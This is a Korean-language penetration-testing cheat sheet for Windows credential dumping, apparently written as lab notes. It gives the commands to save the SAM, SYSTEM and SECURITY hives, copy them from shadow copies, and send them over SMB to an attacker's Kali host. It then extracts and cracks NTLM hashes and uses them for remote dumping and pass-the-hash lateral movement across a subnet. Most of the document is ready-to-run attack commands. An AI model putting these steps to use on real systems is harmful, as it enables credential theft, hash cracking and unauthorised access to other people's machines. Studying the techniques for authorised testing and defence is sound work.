# Sam System Dump

# 윈도우 권한상승 — SAM/SYSTEM 덤프

로컬 사용자 NTLM 해시 추출. 관리자 권한으로 실행한 셸 또는 SeBackupPrivilege 필요.

---

## 원리 — 세 하이브의 역할과 접근 제한

```
1) SAM      : 로컬 계정 NTLM 해시 보관 (암호화된 상태, 단독으로는 해독 불가)
2) SYSTEM   : SAM 복호화용 부트키(syskey) 보관 — 이 키 없으면 SAM 덤프해도 해석 불가
3) SECURITY : LSA Secrets 보관 (캐시된 도메인 로그온, 서비스 계정 평문 비번 등)
```

로컬 계정 해시만 추출할 때는 SAM과 SYSTEM이 필요하고, 캐시된 도메인 로그온과 LSA Secrets까지 확인할 때는 SECURITY도 필요하다. 세 하이브 중 하나라도 빠지면 완전한 크리덴셜 복원이 안 된다. Windows는 부팅 중 SAM 파일에 커널 레벨 잠금을 걸어서 관리자도 `copy`로는 못 가져간다. `reg save`는 파일 복사가 아니라 레지스트리 API를 통한 논리적 export라서 이 잠금을 우회하는 정식 경로다 (관리자 권한으로 실행한 셸 또는 SeBackupPrivilege 필요).

---

## 레지스트리에서 직접 저장

대상 Windows의 관리자 권한 CMD 또는 PowerShell에서 실행한다. 일반 셸에서 `A required privilege is not held by the client`가 나오면 관리자 권한으로 다시 연다.

```cmd
mkdir C:\Temp
reg save HKLM\SAM C:\Temp\sam.hive
reg save HKLM\SYSTEM C:\Temp\system.hive
reg save HKLM\SECURITY C:\Temp\security.hive
```

---

## Volume Shadow Copy (복사 제한 우회)

파일 잠금은 살아있는 파일에만 걸린다. VSS로 그 순간의 스냅샷을 뜨면, 스냅샷은 잠금 없는 별개 파일이라 복사할 수 있다. 다만 스냅샷 생성과 파일 접근에는 해당 환경의 권한과 명령 지원이 필요하다. 2021년 HiveNightmare/SeriousSAM은 시스템 파일의 ACL이 과도하게 허용되어 일반 사용자가 기존 섀도 복사본의 SAM 등 민감한 파일을 읽을 수 있었던 취약점이다.

아래 `vssadmin create shadow`는 해당 명령을 지원하는 Windows 환경에서 관리자 권한 CMD로 실행한다. Windows 10 실습에서는 먼저 위의 `reg save` 절차를 사용한다.

```cmd
:: VSS 생성
vssadmin create shadow /for=C:

:: 경로에서 복사(출력된 Shadow Device Name 사용)
copy \\?\GLOBALROOT\Device\HarddiskVolumeShadowCopy1\Windows\System32\config\SAM C:\Temp\
copy \\?\GLOBALROOT\Device\HarddiskVolumeShadowCopy1\Windows\System32\config\SYSTEM C:\Temp\
:: NTDS.dit는 도메인 컨트롤러에만 있으며, 실제 DB 경로를 확인해야 함
copy \\?\GLOBALROOT\Device\HarddiskVolumeShadowCopy1\Windows\NTDS\ntds.dit C:\Temp\
```

---

## 칼리로 전송 후 파싱


```bash
# SMB 공유로 전송 받기(kali)
mkdir -p /tmp/loot
impacket-smbserver share /tmp/loot -smb2support
# 445/TCP 포트 권한 오류가 나면: sudo impacket-smbserver share /tmp/loot -smb2support
```

대상 Windows의 CMD 또는 PowerShell에서 실행한다. 칼리의 SMB 서버는 전송이 끝날 때까지 켜둔다.

```cmd
copy C:\Temp\sam.hive \\<칼리IP>\share\
copy C:\Temp\system.hive \\<칼리IP>\share\
copy C:\Temp\security.hive \\<칼리IP>\share\
```

```bash
# 해시 추출
cd /tmp/loot
impacket-secretsdump -sam sam.hive -system system.hive -security security.hive LOCAL | tee secretsdump.txt

# SAM 출력의 네 번째 필드(NT 해시)를 hashes.txt에 저장 - : 과 ::: 사이 문자열만
awk -F: '$2 ~ /^[0-9]+$/ && length($4) == 32 { print $4 }' secretsdump.txt > hashes.txt

# 크랙
hashcat -m 1000 hashes.txt /usr/share/wordlists/rockyou.txt
john --format=NT hashes.txt --wordlist=/usr/share/wordlists/rockyou.txt
```

---

## 원격 덤프 (관리자 자격증명 확보 후)

```bash
impacket-secretsdump corp.local/Administrator:'Password!'@<IP>
impacket-secretsdump -hashes :<NTLM> Administrator@<IP>

# netexec
nxc smb <IP> -u Administrator -p 'Password!' --sam
nxc smb <IP> -u Administrator -p 'Password!' --lsa
```

---

## 해시로 PtH

```bash
impacket-psexec -hashes :<NTLM> Administrator@<IP>
evil-winrm -i <IP> -u Administrator -H <NTLM>
nxc smb <서브넷>/24 -u Administrator -H <NTLM> --local-auth
```

